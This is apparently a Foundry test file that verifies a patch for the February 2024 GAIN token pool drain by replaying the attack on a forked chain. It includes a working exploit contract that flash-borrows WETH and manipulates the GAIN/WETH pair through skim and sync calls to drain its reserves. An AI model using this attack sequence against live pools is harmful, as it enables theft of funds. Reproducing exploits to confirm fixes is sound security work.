// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the GAIN (GainOS, Feb 2024) pool drain.
//
// The fix (patch/fix.diff): GAIN.balanceOf() returns _gonBalances[who] / _gonsPerFragment
// for every account. That is the rate transfer() already uses to turn a token amount into
// gons, so a SideA/SideB holder (the GAIN/WETH pair is on SideA) no longer reports ~8.6e11
// times more GAIN than it can move. The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/GAIN.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-02-GAIN_exp --match-path test/GAIN_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IGain is IERC20Like {
    function manualSync() external;
    function _children_of_gainos(address) external view returns (string memory);
}

interface IUniV3Flash {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IUniV2Pair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function skim(address to) external;
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

IERC20Like constant WETH = IERC20Like(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IGain constant GAIN = IGain(0xdE59b88abEFA5e6C8aA6D742EeE0f887Dab136ac);
IUniV3Flash constant UNIV3_USDT_WETH = IUniV3Flash(0xc7bBeC68d12a0d1830360F8Ec58fA599bA1b0e9b);
IUniV2Pair constant PAIR = IUniV2Pair(0x31d80EA33271891986D873B397d849A92EF49255);

/// The DeFiHackLabs attack from test/GAIN_exp.sol (flash callback + exploitGAIN), moved into
/// its own contract so it can run against both versions. Same calls, same constants.
contract GainAttacker {
    uint256 constant TOTAL_BORROWED = 0.1 ether;

    function run() external {
        UNIV3_USDT_WETH.flash(address(this), TOTAL_BORROWED, 0, "");
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes memory) external {
        require(msg.sender == address(UNIV3_USDT_WETH), "only flash pool");
        WETH.transfer(address(PAIR), TOTAL_BORROWED);
        PAIR.swap(0, 100_000, address(this), "");
        GAIN.transfer(address(PAIR), 100);
        PAIR.skim(address(this));
        PAIR.sync();
        GAIN.transfer(address(PAIR), 188);
        PAIR.skim(address(this));
        PAIR.sync();
        GAIN.transfer(address(PAIR), 130_000_000_000_000);
        uint256 leaveDust = WETH.balanceOf(address(PAIR)) - WETH.balanceOf(address(PAIR)) / 100;
        PAIR.swap(leaveDust, 0, address(this), "");
        WETH.transfer(address(UNIV3_USDT_WETH), TOTAL_BORROWED + fee0);
    }
}

contract GainPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xde59b88abefa5e6c8aa6d742eee0f887dab136ac.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_277_620 - 1);
        vm.label(address(GAIN), "GAIN");
        vm.label(address(PAIR), "Uniswap V2: GAIN/WETH");
        vm.label(address(WETH), "WETH");
    }

    function _applyPatch() internal {
        vm.etch(address(GAIN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Buy GAIN from the pair with `wethIn` WETH (an honest Uniswap V2 swap, exact-in).
    function _buyGain(address buyer, uint256 wethIn) internal returns (uint256 gainOut) {
        (uint112 r0, uint112 r1,) = PAIR.getReserves(); // token0 = WETH, token1 = GAIN
        uint256 inWithFee = wethIn * 997;
        gainOut = (inWithFee * r1) / (uint256(r0) * 1000 + inWithFee);
        deal(address(WETH), buyer, wethIn);
        vm.startPrank(buyer);
        WETH.transfer(address(PAIR), wethIn);
        PAIR.swap(0, gainOut, buyer, "");
        vm.stopPrank();
    }

    /// Control: on the original code the attack drains the pair's WETH.
    function test_vulnerable_drainsPairWeth() public {
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        GainAttacker attacker = new GainAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH after", WETH.balanceOf(address(PAIR)), 18);
        assertGt(WETH.balanceOf(address(attacker)), 6 ether, "attacker should net > 6 WETH");
        assertLt(WETH.balanceOf(address(PAIR)), 0.1 ether, "pair should be drained");
    }

    /// Control for the root cause: a SideA holder cannot transfer the balance balanceOf() reports.
    function test_vulnerable_sidedBalanceNotTransferable() public {
        address alice = makeAddr("alice");
        // Buy 100,000 GAIN units, as the attack's first swap does (sized off the inflated
        // reserve, an honest 0.01 WETH buy would ask the pair for more GAIN than it can send).
        deal(address(WETH), alice, 0.001 ether);
        vm.startPrank(alice);
        WETH.transfer(address(PAIR), 0.001 ether);
        PAIR.swap(0, 100_000, alice, "");
        vm.stopPrank();
        assertEq(GAIN._children_of_gainos(alice), "SideA", "new holder is put on SideA");
        uint256 reported = GAIN.balanceOf(alice);
        emit log_named_uint("vulnerable: alice bought (GAIN units)", 100_000);
        emit log_named_uint("vulnerable: alice balanceOf (SideA view)", reported);
        vm.prank(alice);
        // transfer() converts the amount to gons with _gonsPerFragment: 8.6e16 * _gonsPerFragment
        // overflows uint256 (Panic 0x11), far more gons than alice holds.
        vm.expectRevert(stdError.arithmeticError);
        GAIN.transfer(makeAddr("bob"), reported);
    }

    /// The same attack on the patched code, from the same fork state: it reverts at its first
    /// swap and the pair keeps all of its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        (uint112 r0Before, uint112 r1Before,) = PAIR.getReserves();
        emit log_named_uint("patched: pair GAIN balanceOf (one divisor)", GAIN.balanceOf(address(PAIR)));
        emit log_named_uint("patched: pair GAIN reserve (synced from the SideA view)", r1Before);

        GainAttacker attacker = new GainAttacker();
        vm.expectRevert(bytes("UniswapV2: K"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = PAIR.getReserves();
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(WETH.balanceOf(address(PAIR)), pairWethBefore, "pair keeps its WETH");
        assertEq(r0After, r0Before, "WETH reserve unchanged");
        assertEq(r1After, r1Before, "GAIN reserve unchanged");
    }

    /// The patched token with the pool re-synced to the honest balance (GAIN.manualSync()):
    /// the same attack still fails, because the attacker only ever holds the ~1e5 GAIN it
    /// bought and cannot send the 1.3e14 GAIN of its last step.
    function test_patched_exploitBlockedAfterSync() public {
        _applyPatch();
        GAIN.manualSync();
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        (, uint112 r1,) = PAIR.getReserves();
        assertEq(r1, GAIN.balanceOf(address(PAIR)), "reserve now equals the honest balance");

        GainAttacker attacker = new GainAttacker();
        vm.expectRevert(bytes("SafeMath: subtraction overflow")); // GAIN.transfer(pair, 1.3e14)
        attacker.run();

        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(WETH.balanceOf(address(PAIR)), pairWethBefore, "pair keeps its WETH");
    }

    /// The patched token still trades: an honest user buys GAIN from the re-synced pool, holds
    /// exactly what the swap delivered, and can transfer all of it (minus GAIN's 14% fee).
    function test_patched_buyAndTransferFullBalance() public {
        _applyPatch();
        GAIN.manualSync();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");

        uint256 out = _buyGain(alice, 0.01 ether);
        uint256 aliceBal = GAIN.balanceOf(alice);
        emit log_named_uint("patched: GAIN bought (pair out)", out);
        emit log_named_uint("patched: alice balanceOf", aliceBal);
        assertEq(GAIN._children_of_gainos(alice), "SideA", "alice still gets a side");
        assertEq(aliceBal, out, "alice's balance is exactly what the pair sent (the pair pays no fee)");

        vm.prank(alice);
        GAIN.transfer(bob, aliceBal);
        assertEq(GAIN.balanceOf(alice), 0, "alice could move her whole reported balance");
        assertApproxEqAbs(GAIN.balanceOf(bob), aliceBal * 860 / 1000, 1, "bob receives it minus the fee");
    }
}
